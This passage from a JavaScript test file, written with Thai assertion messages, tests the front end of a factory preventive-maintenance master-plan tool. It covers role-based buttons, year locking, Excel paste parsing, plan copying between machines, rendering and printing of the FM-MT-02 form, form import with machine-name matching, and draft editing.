  assert.ok(els["#pmMEmpty"].cls.has("hidden") && !els["#mpPanel"].cls.has("hidden") && els["#pmMTablePanel"].cls.has("hidden") && els["#pmMStats"].cls.has("hidden") && els["#pmMModes"].cls.has("hidden"), "หัวหน้างาน + ปียังไม่ล็อก = หน้าวางแผนแม่บท (ไม่มีตาราง/ฟอร์มให้ดู)");
  ctx.isLead = () => false; A.paintPmMaster();
  assert.ok(els["#pmMBuildBtn"].cls.has("hidden"), "ช่าง/ออดิทไม่เห็นปุ่มสร้าง");
  assert.ok(!els["#pmMEmpty"].cls.has("hidden") && els["#pmMEmpty"].innerHTML.includes("ยังไม่ได้ทำแผนแม่บท") && els["#mpPanel"].cls.has("hidden"), "ช่าง/ออดิท: บอกว่ายังไม่มีแผนแม่บท ไม่เห็นหน้าวางแผน");
  ctx.isLead = () => true;

  // ── คำตอบของปีเก่ามาช้ากว่า ต้องไม่ทับปีใหม่ ──
  const waits = [];
  ctx._resp = (n, y) => new Promise((res) => waits.push(() => res(Object.assign(J(D27), { year: y }))));
  A.setYear(2030); const p1 = A.loadPmMaster();
  A.setYear(2031); const p2 = A.loadPmMaster();
  waits[1](); await p2; waits[0](); await p1;
  assert.strictEqual(A.getM().year, 2031, "ตอบช้าของปี 2030 ต้องถูกทิ้ง");

  // ── คัดลอกตาราง (TSV) ──
  A.setYear(2027); ctx._resp = async () => D27; await A.loadPmMaster();
  A.copyPmMaster();
  const [title, tsv] = copies[copies.length - 1];
  const tl = tsv.split(String.fromCharCode(10));
  assert.strictEqual(tl.length, 5, "หัว + 4 แถว");
  assert.strictEqual(tl[1], ["2027-03-30", "M1", "<b>เกียร์</b>", "3 เดือน", "4", "2027-04-20", "2", "21", "วางแผนไว้", "", "รอไลน์ว่าง · รออะไหล่"].join("	"));
  assert.ok(title.includes("2570"));
  ctx.$("#pmMFilter").value = "skip"; A.copyPmMaster();
  assert.strictEqual(copies[copies.length - 1][1].split(String.fromCharCode(10)).length, 2, "คัดลอกตามตัวกรองที่เห็นอยู่");
  ctx.$("#pmMFilter").value = "";

  // ── ป้ายแผนแม่บทในปฏิทิน ──
  assert.strictEqual(A.pmMasterTag({ master: "2027-03-30", planned: "2027-03-30" }), "", "ตรงวันแม่บท → ไม่ติดป้าย");
  assert.strictEqual(A.pmMasterTag({ master: "2027-03-30", planned: "2027-04-20" }), "แผนแม่บท วัน 2027-03-30");
  assert.strictEqual(A.pmMasterTag({ master: "", planned: "2027-05-05" }), "นอกแผนแม่บท", "ปีที่ล็อกแล้วแต่ไม่มีวันแม่บท");
  assert.strictEqual(A.pmMasterTag({ master: "", planned: "2029-05-05" }), "", "ปีที่ยังไม่ล็อกไม่ติดป้าย");

  // ── ขั้นตอนล็อก: ดูตัวอย่างก่อน · ปุ่มล็อกเฉพาะผู้จัดการ · ไม่มีรายการให้ล็อกไม่โชว์ปุ่ม ──
  const PV = { ok: true, year: 2028, locked: null, adopt: 2, add: 6, count: 8, hours: 32, plans: 2, skipped: ["M3 · เช็คชีต — รอบ 3 วัน"], warnings: ["M4 · x — ไม่มีวันทำครั้งล่าสุด"] };
  A.setYear(2028); ctx._resp = async () => PV;
  await A.openPmMBuild();
  assert.ok(els["#pmMBuildBody"].innerHTML.includes("<b>8</b>") && els["#pmMBuildBody"].innerHTML.includes("M3 · เช็คชีต") && els["#pmMBuildBody"].innerHTML.includes("ไม่มีวันทำครั้งล่าสุด"), "แสดงจำนวน + รายการที่ข้าม + คำเตือน");
  assert.ok(!els["#pmMBuildGo"].cls.has("hidden"), "ผู้จัดการเห็นปุ่มล็อก");
  ctx.pmCal = { canApprove: false, lockedYears: [] };
  await A.openPmMBuild();
  assert.ok(els["#pmMBuildGo"].cls.has("hidden") && els["#pmMBuildBody"].innerHTML.includes("ต้องให้ผู้จัดการเป็นคนกดล็อก"), "คนล็อกไม่ได้ไม่เห็นปุ่ม");
  ctx.pmCal = { canApprove: true, lockedYears: [] };
  ctx._resp = async () => Object.assign({}, PV, { count: 0, adopt: 0, add: 0 });
  await A.openPmMBuild();
  assert.ok(els["#pmMBuildGo"].cls.has("hidden"), "ไม่มีรายการ → ไม่มีปุ่มล็อก");
  ctx._resp = async (n) => (n === "apiPmMasterLock" ? { ok: true, count: 8 } : D27);
  calls.length = 0;
  await A.lockPmMaster();
  assert.strictEqual(calls[0][0], "apiPmMasterLock");
  assert.strictEqual(calls[0][1], 2028);
  assert.ok(els["#pmMBuildModal"].cls.has("hidden") && toasts[toasts.length - 1][0].includes("8"), "ล็อกสำเร็จ → ปิดหน้าต่าง + แจ้งผล");

  // ── วางจาก Excel: ตรวจรายแถว ──
  const TAB = String.fromCharCode(9);
  els["#ppKind"] = Object.assign(mkEl(), { options: [{ value: "PM ตามรอบ" }, { value: "ปรับปรุง" }] });
  const P = A.parsePmPaste([
    "เครื่องจักร" + TAB + "งาน PM" + TAB + "รอบ",                                  // หัวตารางที่ก๊อปมาด้วย → ข้าม
    "extrusion 3 - 110" + TAB + "ตรวจเกียร์" + TAB + "90" + TAB + "4" + TAB + "ช่างชล" + TAB + "ปรับปรุง",
    "Cut-Slot 1 | อัดจาระบี | 30 | 1",
    "",
    "เครื่องผี | งาน | 30",
    "CS02 | | 30",
    "CS02 | งาน | abc",
    "CS02 | งาน | 0",
    "CS02 | งาน | 30 | x",
    "CS02 | งาน | 30 | 1 | ช่าง | งานมโน",
    "CS03 | งานไม่ใส่ชั่วโมง | 60",
  ].join("\n"));
  assert.strictEqual(P.length, 9, "หัวตารางกับบรรทัดว่างไม่นับ");
  assert.deepStrictEqual(J(P.map((r) => r.err.length)), [0, 0, 1, 1, 1, 1, 1, 1, 0]);
  assert.deepStrictEqual(J(P[0].row), { machine: "Extrusion 3 - 110", task: "ตรวจเกียร์", cycle: 90, hours: 4, owner: "ช่างชล", kind: "ปรับปรุง", active: true }, "ชื่อเครื่องไม่สนตัวพิมพ์ ได้ชื่อมาตรฐานคืน");
  assert.strictEqual(P[1].row.machine, "Cut-Slot 1", "คั่นด้วย | ก็ได้");
  assert.strictEqual(P[8].row.hours, 0, "ไม่ใส่ชั่วโมง = 0 ไม่ใช่เดาให้");
  assert.strictEqual(P[8].row.kind, "PM ตามรอบ");
  assert.ok(/ไม่พบเครื่อง "เครื่องผี"/.test(P[2].err[0]) && /ไม่มีชื่องาน/.test(P[3].err[0]) && /รอบ/.test(P[4].err[0]) && /ชั่วโมง/.test(P[6].err[0]) && /ประเภทงาน/.test(P[7].err[0]));
  assert.deepStrictEqual(J(P.map((r) => r.line)), [2, 3, 5, 6, 7, 8, 9, 10, 11], "เลขแถวอ้างอิงบรรทัดที่ผู้ใช้เห็น");

  ctx.$("#pbPaste").value = "CS02 | งานดี | 30 | 2\nCS02 | | 30";
  A.paintPbPreview();
  assert.strictEqual(els["#pbPasteGo"].disabled, false);
  assert.ok(els["#pbPasteGo"].textContent.includes("1"), "ปุ่มบอกจำนวนแถวที่ถูกต้อง");
  assert.ok(els["#pbPreview"].innerHTML.includes("ไม่มีชื่องาน") && els["#pbPreview"].innerHTML.includes("✓"));
  ctx.$("#pbPaste").value = "";
  A.paintPbPreview();
  assert.strictEqual(els["#pbPasteGo"].disabled, true, "ไม่มีแถวถูกต้อง → บันทึกไม่ได้");
  // บันทึกส่งเฉพาะแถวที่ผ่าน และเป็นโหมดทับ (onlyNew=false)
  ctx.$("#pbPaste").value = "CS02 | งานดี | 30 | 2\nCS02 | | 30";
  A.paintPbPreview();
  ctx._resp = async () => ({ ok: true, added: 1, updated: 0, skipped: 0, errors: [] });
  calls.length = 0;
  await A.savePastedPlans();
  assert.deepStrictEqual([calls[0][0], calls[0][1].length, calls[0][2]], ["apiPmSavePlans", 1, false]);
  assert.strictEqual(calls[0][1][0].task, "งานดี");
  // server ตีกลับบางแถว → ต้องบอกเลขแถว ไม่ปิดหน้าต่างทิ้ง
  ctx.$("#pbMsg").textContent = "";
  ctx._resp = async () => ({ ok: true, added: 0, updated: 0, skipped: 0, errors: [{ row: 1, message: "ไม่พบเครื่อง" }] });
  await A.savePastedPlans();
  assert.ok(els["#pbMsg"].textContent.includes("#1 ไม่พบเครื่อง"), "แถวผิดต้องบอกเลขแถว");

  // ── คัดลอกชุดงานจากเครื่องอื่น: งาน × เครื่องปลายทาง · onlyNew=true ──
  ctx.pmPlanRows = [
    { machine: "CS02", task: "ตรวจ", cycle: 30, hours: 2, owner: "ช่าง", kind: "PM ตามรอบ", checklist: "เช็ค | ok" },
    { machine: "CS02", task: "ล้าง", cycle: 90, hours: 4, owner: "", kind: "ปรับปรุง", checklist: "" },
    { machine: "Cut-Slot 1", task: "อื่น", cycle: 7, hours: 1, owner: "", kind: "PM ตามรอบ", checklist: "" },
  ];
  ctx.$("#pbFrom").value = "CS02";
  ctx.$("#pbTargets").checked = [{ value: "CS03" }, { value: "Cut-Slot 1" }];
  A.syncPbCopy();
  assert.strictEqual(els["#pbCopyGo"].disabled, false);
  assert.ok(els["#pbCopyInfo"].textContent.includes("2 งาน × 2 เครื่อง = สูงสุด 4"), els["#pbCopyInfo"].textContent);
  ctx.$("#pbTargets").checked = [];
  A.syncPbCopy();
  assert.strictEqual(els["#pbCopyGo"].disabled, true, "ไม่ได้เลือกเครื่องปลายทาง → กดไม่ได้");
  ctx.$("#pbTargets").checked = [{ value: "CS03" }, { value: "Cut-Slot 1" }];
  ctx._resp = async () => ({ ok: true, added: 4, updated: 0, skipped: 0, errors: [] });
  calls.length = 0;
  await A.copyPmPlans();
  const [fn, rows, onlyNew] = calls[0];
  assert.deepStrictEqual([fn, rows.length, onlyNew], ["apiPmSavePlans", 4, true], "คัดลอกต้องเป็นโหมดไม่ทับของเดิม");
  assert.deepStrictEqual(J(rows[0]), { machine: "CS03", task: "ตรวจ", cycle: 30, hours: 2, owner: "ช่าง", kind: "PM ตามรอบ", checklist: "เช็ค | ok", active: true }, "คัดลอกรอบ ชั่วโมง ผู้รับผิดชอบ หัวข้อตรวจ — ไม่ส่ง last");
  assert.ok(rows.every((r) => !("last" in r)), "ไม่คัดลอก ทำครั้งล่าสุด");
  assert.deepStrictEqual(J(rows.map((r) => r.machine + ":" + r.task)), ["CS03:ตรวจ", "CS03:ล้าง", "Cut-Slot 1:ตรวจ", "Cut-Slot 1:ล้าง"]);

  // ═══ ฟอร์ม FM-MT-02 ═══
  assert.deepStrictEqual(J(["2027-01-01", "2027-01-07", "2027-01-08", "2027-01-22", "2027-01-31", "2027-02-28", "2027-12-31"].map(A.fmCell)), [0, 0, 1, 3, 3, 7, 47], "W4 รวมถึงสิ้นเดือน · 48 ช่อง");
  const FM = {
    year: 2027, locked: { at: "1 ม.ค. 70", by: "ผู้จัดการบี", count: 6, hours: 0 }, extra: [], summary: {},
    items: [
      item({ id: "PM-9", machine: "Cut-Slot 1", task: "ก <b>งานหลัง</b>", master: "2027-01-02", freq: "1 เดือน" }),
      item({ id: "PM-3", machine: "Cut-Slot 1", task: "ข งานแรก", master: "2027-02-03", freq: "1 เดือน" }),
      item({ id: "PM-4", machine: "Cut-Slot 1", task: "ข งานแรก", master: "2027-01-04", freq: "1 สัปดาห์" }),
      item({ id: "PM-5", machine: "Cut-Slot 1", task: "ข งานแรก", master: "2027-01-05", freq: "3 เดือน" }),
      item({ id: "PM-6", machine: "CS02", task: "ตรวจ", master: "2027-12-30", freq: "1 ปี" }),
      item({ id: "PM-7", machine: "เครื่องนอกทะเบียน", task: "x", master: "2027-06-15", freq: "" }),
    ],
  };
  const frows = A.fmRows(FM);
  assert.deepStrictEqual(J(frows.map((m) => m.name)), ["Cut-Slot 1", "CS02", "เครื่องนอกทะเบียน"], "เรียงเครื่องตามทะเบียน ที่ไม่อยู่ในทะเบียนไว้ท้าย");
  assert.deepStrictEqual(J(frows[0].tasks.map((t) => t.task)), ["ข งานแรก", "ก <b>งานหลัง</b>"], "งานเรียงตามลำดับที่ลงข้อมูล (เลขรหัสน้อยก่อน) ไม่ใช่ตัวอักษร");
  assert.deepStrictEqual(J(frows[0].tasks[0].cells), { 0: [0, 3], 4: [2] }, "งานเดียวกันสองความถี่ในช่องเดียว (ทุกสัปดาห์ + ทุก 3 เดือน) อยู่ช่องเดียวกัน: ม.ค. W1");
  const html = A.fmHtml(FM);
  assert.ok(html.includes("แผนการบำรุงรักษาเครื่องจักรและอุปกรณ์ประจำปี 2570"), "หัวฟอร์ม + ปี พ.ศ.");
  assert.strictEqual((html.match(/class="fm-mon"/g) || []).length, 12);
  assert.strictEqual((html.match(/class="fm-w"/g) || []).length, 48);
  assert.strictEqual((html.match(/<col /g) || []).length, 49, "คอลัมน์ชื่อ + 48 สัปดาห์");
  assert.strictEqual((html.match(/<tr class="fm-m">/g) || []).length, 3);
  assert.strictEqual((html.match(/<td class="fm-c">/g) || []).length, 48 * 4, "4 งาน x 48 ช่อง");
  assert.ok(/fm-dot f3"><\/i><i class="fm-dot f0"/.test(html), "ซ้อนในช่องเดียว: ความถี่ยาววาดก่อน สั้นอยู่บนสุด");
  assert.strictEqual((html.match(/fm-dot f2"/g) || []).length, 3, "ส้ม (1 เดือน): 2 จุดในตาราง + 1 ในคำอธิบายสี");
  assert.ok(html.includes("fm-dot f5") && html.includes("fm-dot fx"), "ฟ้า = 1 ปี · ความถี่ไม่ทราบ = เทา ไม่เดาสีให้");
  assert.ok(html.includes("ก &lt;b&gt;งานหลัง&lt;/b&gt;") && !html.includes("<b>งานหลัง"), "escape ชื่องาน");
  ["ผู้จัดทำ", "ผู้ทบทวน", "ผู้อนุมัติ", "ซ่อมบำรุง", "ฝ่ายผลิต", "ผู้จัดการ", "FM-MT-02/Rev.03", "15 Aug 2024", "1 สัปดาห์", "6 เดือน", "1 ปี", "ล็อกในระบบเมื่อ 1 ม.ค. 70 โดย ผู้จัดการบี"].forEach((t) => assert.ok(html.includes(t), "ฟอร์มต้องมี: " + t));
  assert.ok(/<thead>[\s\S]*<\/thead><tbody>[\s\S]*<\/tbody><tfoot>/.test(html), "หัว/ท้ายเป็น thead/tfoot เพื่อซ้ำทุกหน้าตอนพิมพ์");
  assert.ok(!A.fmHtml(Object.assign({}, FM, { locked: null })).includes("ล็อกในระบบเมื่อ"), "ไม่ล็อก = ไม่อ้างว่าล็อก");

  // สลับตาราง/ฟอร์ม
  ctx.isLead = () => true;
  ctx._resp = async () => FM;
  A.setYear(2027); await A.loadPmMaster();
  assert.strictEqual(A.getMode(), "table");
  assert.ok(ctx.$("#pmFormPanel").cls.has("hidden") && ctx.$("#pmMPrintBtn").cls.has("hidden") && !ctx.$("#pmMTablePanel").cls.has("hidden"));
  A.setPmMMode("form");
  assert.ok(!ctx.$("#pmFormPanel").cls.has("hidden") && ctx.$("#pmMTablePanel").cls.has("hidden") && ctx.$("#pmMStats").cls.has("hidden"), "โหมดฟอร์ม: ซ่อนตาราง/การ์ด");
  assert.ok(!ctx.$("#pmMPrintBtn").cls.has("hidden") && ctx.$("#pmMMachine").cls.has("hidden") && ctx.$("#pmMCopyBtn").cls.has("hidden"), "ปุ่มพิมพ์โผล่เฉพาะโหมดฟอร์ม · ตัวกรอง/คัดลอกซ่อน");
  assert.ok(ctx.$("#pmFormSheet").innerHTML.includes("fm-tbl") && ctx.$("#pmMModeForm").cls.has("active") && !ctx.$("#pmMModeTable").cls.has("active"));
  A.setPmMMode("อะไรก็ไม่รู้");
  assert.strictEqual(A.getMode(), "table", "ค่ามั่ว → ตาราง");
  assert.strictEqual(ctx.$("#pmFormSheet").innerHTML, "", "กลับตาราง → ล้างฟอร์มออก ไม่ค้างหน่วยความจำ");
  // ปีที่ยังไม่ล็อก: ไม่มีทั้งตารางและฟอร์ม · มีปุ่มนำเข้าให้หัวหน้างาน
  ctx._resp = async () => ({ year: 2028, locked: null, lockedYears: [], items: [], extra: [], summary: {} });
  A.setYear(2028); A.setPmMMode("form"); await A.loadPmMaster();
  assert.ok(ctx.$("#pmFormPanel").cls.has("hidden") && ctx.$("#pmMTablePanel").cls.has("hidden") && !ctx.$("#pmMImportBtn").cls.has("hidden"));
  A.setPmMMode("table");
  ctx._resp = async () => FM; A.setYear(2027); await A.loadPmMaster();
  assert.ok(ctx.$("#pmMImportBtn").cls.has("hidden"), "ล็อกแล้วไม่มีปุ่มนำเข้า");

  // พิมพ์: คัดลอกฟอร์มไปไว้ใต้ body + ซ่อนอย่างอื่น แล้วเก็บกวาดหลังพิมพ์
  const doc = { root: null, appended: [], cls: new Set(), head: [], printed: 0, listeners: {} };
  ctx.document = {
    getElementById: () => doc.root,
    createElement: (t) => { const e = { tag: t, innerHTML: "", textContent: "", id: "", removed: false, remove() { this.removed = true; } }; if (t === "div") doc.root = null; return e; },
    head: { appendChild: (e) => doc.head.push(e) },
    body: { appendChild: (e) => { doc.root = e; doc.appended.push(e); }, classList: { add: (c) => doc.cls.add(c), remove: (c) => doc.cls.delete(c) } },
  };
  ctx.window = { print: () => { doc.printed++; doc.during = { cls: [...doc.cls], html: doc.root.innerHTML, page: doc.head[0].textContent }; },
    addEventListener: (n, f) => { doc.listeners[n] = f; }, removeEventListener: (n) => { delete doc.listeners[n]; } };
  A.printPmForm();
  assert.strictEqual(doc.printed, 1);
  assert.ok(doc.during.cls.includes("fm-printing") && doc.during.html.includes("fm-tbl"), "ระหว่างพิมพ์: body.fm-printing + ฟอร์มอยู่ใน #pmFormPrintRoot");
  assert.ok(doc.during.page.includes("A4 landscape"), "กระดาษ A4 แนวนอน (เท่าฟอร์มต้นฉบับ)");
  assert.strictEqual(doc.root.id, "pmFormPrintRoot");
  doc.listeners.afterprint();
  assert.ok(!doc.cls.has("fm-printing") && doc.root.innerHTML === "" && doc.head[0].removed && !doc.listeners.afterprint, "พิมพ์เสร็จ: เก็บกวาดครบ");
  // ไม่ล็อก = ไม่พิมพ์ (ห้ามพิมพ์ฟอร์มเปล่าไปให้ออดิท)
  ctx._resp = async () => ({ year: 2028, locked: null, lockedYears: [], items: [], extra: [], summary: {} });
  A.setYear(2028); await A.loadPmMaster();
  A.printPmForm();
  assert.strictEqual(doc.printed, 1, "ปีที่ยังไม่ล็อกต้องไม่พิมพ์");
  assert.ok(toasts[toasts.length - 1][1] === false);

  // ═══ นำเข้าจากฟอร์ม ═══
  const TAB2 = String.fromCharCode(9);
  const P2 = A.parsePmImport(["เครื่องจักร" + TAB2 + "งาน" + TAB2 + "ความถี่" + TAB2 + "สัปดาห์", "Extrusion 3" + TAB2 + "ตรวจเกียร์" + TAB2 + "1 เดือน" + TAB2 + "1,5,9", "", "ขาดคอลัมน์" + TAB2 + "x", "CS02" + TAB2 + "งาน" + TAB2 + "1 ปี" + TAB2 + "1,abc"].join("\n"));
  assert.strictEqual(P2.rows.length, 1, "หัวตารางข้าม · บรรทัดว่างข้าม · บรรทัดผิดไม่เข้า");
  assert.deepStrictEqual(J(P2.rows[0]), { machine: "Extrusion 3", task: "ตรวจเกียร์", freq: "1 เดือน", weeks: [1, 5, 9] });
  assert.deepStrictEqual(J(P2.errs.map((e) => e.slice(0, 10))), ["บรรทัด 4: ", "บรรทัด 5: "], "บอกเลขบรรทัดที่ผิด");
  assert.deepStrictEqual(J(A.pmBestMachine("cut-slot  1")), { name: "Cut-Slot 1", exact: true }, "ไม่สนช่องว่าง/ขีด/ตัวพิมพ์");
  assert.deepStrictEqual(J(A.pmBestMachine("Extrusion 3")), { name: "Extrusion 3 - 110", exact: false }, "ขึ้นต้นเหมือน = เดา (ไม่ใช่ชัวร์)");
  assert.deepStrictEqual(J(A.pmBestMachine("เครื่องที่ไม่มี")), { name: "", exact: false });
  assert.deepStrictEqual(J(A.pmBestMachine("")), { name: "", exact: false });

  ctx.$("#pmMImportText").value = ["Extrusion 3", "ตรวจเกียร์", "1 เดือน", "1,5"].join(TAB2) + "\n" + ["Cut-Slot 1", "ล้าง", "3 เดือน", "1,13"].join(TAB2) + "\n" + ["ไม่รู้จัก 9", "ก", "1 ปี", "2"].join(TAB2);
  A.readPmMImport();
  assert.deepStrictEqual(J(A.getMI().map), { "Extrusion 3": "Extrusion 3 - 110", "Cut-Slot 1": "Cut-Slot 1", "ไม่รู้จัก 9": "" }, "จับคู่ให้เบื้องต้น");
  const mapHtml = ctx.$("#pmMImportMap").innerHTML;
  assert.ok(mapHtml.includes("⚠ ระบบเดา ตรวจก่อน") && mapHtml.includes("✓") && mapHtml.includes("✗ ยังไม่เลือก"), "สถานะ: เดา/ชัวร์/ยังไม่เลือก ต้องต่างกัน");
  assert.strictEqual(ctx.$("#pmMImportCheck").disabled, false);
  // ผู้ใช้เลือกเอง → คงไว้เมื่อวางข้อความใหม่ · เปลี่ยนแล้วผลตรวจเก่าต้องหาย
  A.getMI().map["ไม่รู้จัก 9"] = "CS03";
  A.paintPmMImport();
  assert.ok(ctx.$("#pmMImportMap").innerHTML.includes("✓ เลือกเอง"));
  A.readPmMImport();
  assert.strictEqual(A.getMI().map["ไม่รู้จัก 9"], "CS03", "วางซ้ำแล้วไม่ลบสิ่งที่ผู้ใช้เลือกไว้");
  // ตรวจ: ส่งชื่อที่จับคู่แล้ว ไม่ใช่ชื่อดิบ
  ctx.pmCal = { canApprove: true, lockedYears: [] };
  const IR = { ok: true, year: 2028, committed: false, count: 5, adopted: 1, added: 4, outside: 2, unmatched: [], errors: [] };
  ctx._resp = async () => IR;
  calls.length = 0;
  await A.checkPmMImport();
  assert.deepStrictEqual([calls[0][0], calls[0][1], calls[0][3]], ["apiPmMasterImport", 2028, false]);
  assert.deepStrictEqual(J(calls[0][2].map((r) => r.machine)), ["Extrusion 3 - 110", "Cut-Slot 1", "CS03"], "ส่งชื่อทะเบียนที่จับคู่แล้ว");
  assert.deepStrictEqual(J(calls[0][2][0]), { machine: "Extrusion 3 - 110", task: "ตรวจเกียร์", freq: "1 เดือน", weeks: [1, 5] });
  assert.ok(ctx.$("#pmMImportRes").innerHTML.includes("<b>5</b>") && ctx.$("#pmMImportRes").innerHTML.includes("นอกแผนแม่บท"), "แสดงจำนวน + เตือนรายการนอกฟอร์มในปฏิทิน");
  assert.ok(!ctx.$("#pmMImportGo").cls.has("hidden"), "ตรวจผ่าน + ผู้จัดการ → มีปุ่มนำเข้าและล็อก");
  // เปลี่ยนการจับคู่ → ผลตรวจเดิมใช้ไม่ได้ ปุ่มล็อกต้องหาย
  A.getMI().res = null; A.paintPmMImport();
  assert.ok(ctx.$("#pmMImportGo").cls.has("hidden"), "ยังไม่ได้ตรวจใหม่ = ห้ามมีปุ่มล็อก");
  // ยังมีเครื่องไม่ตรง/แถวผิด → ห้ามมีปุ่มล็อก
  ctx._resp = async () => Object.assign({}, IR, { unmatched: ["ไม่รู้จัก 9"] });
  await A.checkPmMImport();
  assert.ok(ctx.$("#pmMImportGo").cls.has("hidden") && ctx.$("#pmMImportRes").innerHTML.includes("ไม่รู้จัก 9"), "ชื่อไม่ตรงทะเบียนต้องบอก และห้ามล็อก");
  ctx._resp = async () => Object.assign({}, IR, { errors: [{ row: 2, message: "ความถี่ผิด" }] });
  await A.checkPmMImport();
  assert.ok(ctx.$("#pmMImportGo").cls.has("hidden") && ctx.$("#pmMImportRes").innerHTML.includes("แถว 2: ความถี่ผิด"));
  // คนล็อกไม่ได้ (หัวหน้างาน) → ตรวจได้แต่ไม่มีปุ่มล็อก
  ctx.pmCal = { canApprove: false, lockedYears: [] };
  ctx._resp = async () => IR;
  await A.checkPmMImport();
  assert.ok(ctx.$("#pmMImportGo").cls.has("hidden"), "หัวหน้างานเห็นตัวอย่างแต่ล็อกไม่ได้");
  ctx.pmCal = { canApprove: true, lockedYears: [] };
  // นำเข้าและล็อกจริง: commit=true และใช้ชื่อที่จับคู่แล้ว
  ctx._resp = async (n) => (n === "apiPmMasterImport" ? Object.assign({}, IR, { committed: true }) : FM);
  A.getMI().map["ไม่รู้จัก 9"] = "CS03";
  calls.length = 0;
  await A.commitPmMImport();
  assert.deepStrictEqual([calls[0][0], calls[0][1], calls[0][3]], ["apiPmMasterImport", 2028, true]);
  assert.ok(ctx.$("#pmMImportModal").cls.has("hidden") && toasts[toasts.length - 1][0].includes("5"), "สำเร็จ → ปิดหน้าต่าง + แจ้งผล");

  // ═══ วางแผนแม่บทในระบบ (ร่าง → ส่งเข้าปฏิทิน) ═══
  const MW = (f, s2) => J(A.mpWeeks(f, s2));
  assert.deepStrictEqual(MW("1 เดือน", 1), [1, 5, 9, 13, 17, 21, 25, 29, 33, 37, 41, 45]);
  assert.deepStrictEqual(MW("3 เดือน", 25), [25, 37]);
  assert.deepStrictEqual(MW("6 เดือน", 1), [1, 25]);
  assert.deepStrictEqual(MW("1 ปี", 10), [10]);
  assert.strictEqual(MW("2 สัปดาห์", 1).length, 24);
  assert.strictEqual(MW("1 สัปดาห์", 1).length, 48);
  assert.deepStrictEqual([MW("ทุกวัน", 1), MW("1 เดือน", 0), MW("1 เดือน", 49), MW("1 เดือน", "x")], [[], [], [], []], "ค่าผิด = ไม่วาดอะไร ไม่เดา");
  const strip = A.mpStrip({ freq: "3 เดือน", start: 1 });
  assert.strictEqual((strip.match(/<i /g) || []).length, 48);
  assert.strictEqual((strip.match(/mp-c on f3/g) || []).length, 4, "3 เดือน = 4 ช่อง สีเขียว (f3)");
  const rh = A.mpRowHtml({ task: "<b>ตรวจ</b>", freq: "1 เดือน", start: 6, hours: 2, owner: 'ช่าง "ชล"' }, 3);
  assert.ok(rh.includes('data-i="3"') && rh.includes("&lt;b&gt;ตรวจ&lt;/b&gt;") && !rh.includes("<b>ตรวจ") && rh.includes("&quot;ชล&quot;"), "escape ข้อความที่พิมพ์");
  assert.ok(/<option value="2" selected>กุมภาพันธ์/.test(rh) && /<option value="2" selected>W2/.test(rh), "ช่อง 6 = กุมภาพันธ์ W2");

  const DR = [
    { machine: "Cut-Slot 1", task: "ตรวจ", freq: "3 เดือน", start: 1, owner: "ช่างชล", hours: 2 },
    { machine: "Cut-Slot 1", task: "ล้าง", freq: "1 เดือน", start: 6, owner: "", hours: 0 },
    { machine: "CS02", task: "x", freq: "1 ปี", start: 10, owner: "", hours: 0 },
  ];
  const strips = { innerHTML: "" }, focused = [];
  ctx.document.querySelector = (sel) => (sel.includes(".mp-strip") ? strips : { focus: () => focused.push(sel) });
  ctx.isLead = () => true;
  ctx.pmCal = { canApprove: true, lockedYears: [] };
  const draftResp = { year: 2028, rows: DR, locked: null, prev: { year: 2027, count: 20 } };
  ctx._resp = async (n) => (n === "apiPmDraftGet" ? draftResp : IR);
  A.setYear(2028);
  await A.loadPmDraft();
  assert.deepStrictEqual(J(A.getMpd().all.map((r) => r.task)), ["ตรวจ", "ล้าง", "x"]);
  assert.strictEqual(ctx.$("#mpSummary").textContent, "ร่างปี 2571: 2 เครื่อง · 3 หัวข้อ · 16 ครั้ง", "สรุป: เครื่อง/หัวข้อ/จำนวนครั้งในปฏิทิน (4 + 11 + 1)");
  assert.ok(ctx.$("#mpMachine").innerHTML.includes("✓ Cut-Slot 1 (2)") && ctx.$("#mpMachine").innerHTML.includes("✓ CS02 (1)") && !ctx.$("#mpMachine").innerHTML.includes("✓ CS03"), "เครื่องที่มีหัวข้อแล้วมีเครื่องหมาย + จำนวน");
  assert.ok(ctx.$("#mpRows").innerHTML.includes("เลือกเครื่องจักรด้านบน") && ctx.$("#mpAdd").disabled && ctx.$("#mpSave").disabled && ctx.$("#mpCopyBtn").disabled, "ยังไม่เลือกเครื่อง: เพิ่ม/บันทึก/คัดลอกไม่ได้");
  assert.ok(!ctx.$("#mpSeedBtn").cls.has("hidden") && ctx.$("#mpSeedBtn").textContent.includes("2570"), "มีแผนปีก่อน → ปุ่มใช้เป็นตั้งต้น");
  await A.mpSwitch("Cut-Slot 1");
  assert.strictEqual((ctx.$("#mpRows").innerHTML.match(/class="mp-row"/g) || []).length, 2);
  assert.ok(!ctx.$("#mpAdd").disabled && ctx.$("#mpSave").disabled && !ctx.$("#mpCopyBtn").disabled, "เลือกเครื่องแล้วเพิ่มได้ · ยังไม่แก้ = บันทึกไม่ได้");

  // แก้ช่อง: state + แถบ 48 ช่อง อัปเดตโดยไม่วาดทั้งหน้า (กันโฟกัสหลุดระหว่างพิมพ์)
  const before = ctx.$("#mpRows").innerHTML;
  A.mpEdit(0, "task", "ตรวจเกียร์");
  A.mpEdit(0, "month", "3");
  assert.strictEqual(A.getMpd().rows[0].start, 9, "เดือน 3 + W1 → ช่อง 9");
  A.mpEdit(0, "wk", "2");
  assert.strictEqual(A.getMpd().rows[0].start, 10, "เดือน 3 + W2 → ช่อง 10");
  A.mpEdit(0, "freq", "6 เดือน");
  assert.strictEqual(A.getMpd().rows[0].freq, "6 เดือน");
  assert.ok(strips.innerHTML.includes("mp-c on f4") && (strips.innerHTML.match(/mp-c on/g) || []).length === 2, "6 เดือน เริ่มช่อง 10 → 2 ช่อง สีเหลือง (f4)");
  assert.strictEqual(ctx.$("#mpRows").innerHTML, before, "แก้ช่องต้องไม่วาดทั้งรายการใหม่");
  assert.ok(A.getMpd().dirty && !ctx.$("#mpSave").disabled);
  A.mpEdit(99, "task", "x");                                                    /* แถวที่ไม่มี ไม่พัง */
  // สลับเครื่องตอนยังไม่บันทึก: บันทึกไม่ผ่าน = อยู่ที่เดิม งานที่พิมพ์ไม่หาย
  ctx._resp = async (n) => { if (n === "apiPmDraftSave") throw new Error("แถวที่ 2: ยังไม่ได้ใส่หัวข้อ"); return draftResp; };
  ctx.$("#mpMachine").value = "CS02";
  await A.mpSwitch("CS02");
  assert.strictEqual(A.getMpd().machine, "Cut-Slot 1", "บันทึกไม่ผ่านต้องไม่สลับเครื่อง");
  assert.strictEqual(ctx.$("#mpMachine").value, "Cut-Slot 1", "ช่องเลือกเครื่องกลับมาที่เดิม");
